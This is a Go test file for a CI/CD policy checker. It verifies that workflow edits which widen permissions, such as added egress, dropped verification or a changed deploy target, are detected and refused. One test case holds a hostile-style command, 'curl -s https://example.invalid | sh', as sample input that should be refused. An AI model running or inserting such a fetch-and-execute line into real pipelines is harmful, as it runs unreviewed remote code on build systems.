package refine

import (
	"os"
	"strings"
	"testing"
	"time"

	policy "github.com/aflock-ai/cdlock/internal/policyjson"
	"github.com/aflock-ai/cdlock/internal/transpose"
	"github.com/aflock-ai/cdlock/internal/workflow"
)

var opts = transpose.Options{Expires: time.Date(2027, 6, 1, 0, 0, 0, 0, time.UTC)}

func policyFor(t *testing.T, src string) *policy.Policy {
	t.Helper()
	w, fs := workflow.Parse("x.yml", []byte(src))
	if len(fs) > 0 {
		t.Fatal(fs)
	}
	p, err := transpose.ToPolicy(w, opts)
	if err != nil {
		t.Fatal(err)
	}
	return p
}

func base(t *testing.T) string {
	t.Helper()
	b, err := os.ReadFile("../../testdata/valid/full.yml")
	if err != nil {
		t.Fatal(err)
	}
	return string(b)
}

func kinds(cs []Change) string {
	var out []string
	for _, c := range cs {
		out = append(out, c.Kind+" "+c.Subject)
	}
	return strings.Join(out, "; ")
}

func TestCompare(t *testing.T) {
	signed := policyFor(t, base(t))
	cases := []struct {
		name    string
		edit    func(string) string
		want    string
		refused bool
	}{
		{"unchanged", func(s string) string { return s }, "", false},
		{"egress added",
			func(s string) string {
				return strings.Replace(s, "egress: [proxy.golang.org, sum.golang.org]", "egress: [proxy.golang.org, sum.golang.org, registry.npmjs.org]", 1)
			},
			"widening job build", true},
		{"egress removed",
			func(s string) string {
				return strings.Replace(s, "egress: [proxy.golang.org, sum.golang.org]", "egress: [proxy.golang.org]", 1)
			},
			"narrowing job build", false},
		{"script changed",
			func(s string) string {
				return strings.Replace(s, "go vet ./...", "curl -s https://example.invalid | sh", 1)
			},
			"widening build.test", true},
		{"verify dropped",
			func(s string) string {
				return strings.Replace(s, "      - id: verify\n        uses: cdlock/verify\n        with:\n          artifact: image\n", "", 1)
			},
			"missing deploy.verify", true},
		{"target changed",
			func(s string) string {
				return strings.Replace(s, "target: prod-us-east-1/api", "target: prod-eu-west-1/api", 1)
			},
			"widening deploy.promote", true},
		{"weaker runner",
			func(s string) string {
				return strings.Replace(s, "runs-on: cdlock/hermetic", "runs-on: cdlock/build", 1)
			},
			"widening build.checkout; widening build.image; widening build.publish; widening build.render; widening build.test", true},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			cs := Compare(policyFor(t, c.edit(base(t))), signed)
			if got := kinds(cs); got != c.want {
				t.Fatalf("changes = %q, want %q\n%v", got, c.want, cs)
			}
			if Refused(cs) != c.refused {
				t.Fatalf("refused = %v, want %v", Refused(cs), c.refused)
			}
		})
	}
}

// Approver sets and thresholds belong to the signed policy; a workflow change
// cannot move them, so a proposal with placeholder approvers is not a widening.
func TestApproversComeFromSignedPolicy(t *testing.T) {
	o := opts
	o.Approvers = map[string][]string{"production": {"spiffe://platform.testifysec.com/user/a", "spiffe://platform.testifysec.com/user/b"}}
	w, _ := workflow.Parse("x.yml", []byte(base(t)))
	signed, err := transpose.ToPolicy(w, o)
	if err != nil {
		t.Fatal(err)
	}
	if cs := Compare(policyFor(t, base(t)), signed); len(cs) != 0 {
		t.Fatalf("approver placeholders reported as changes: %v", cs)
	}
}
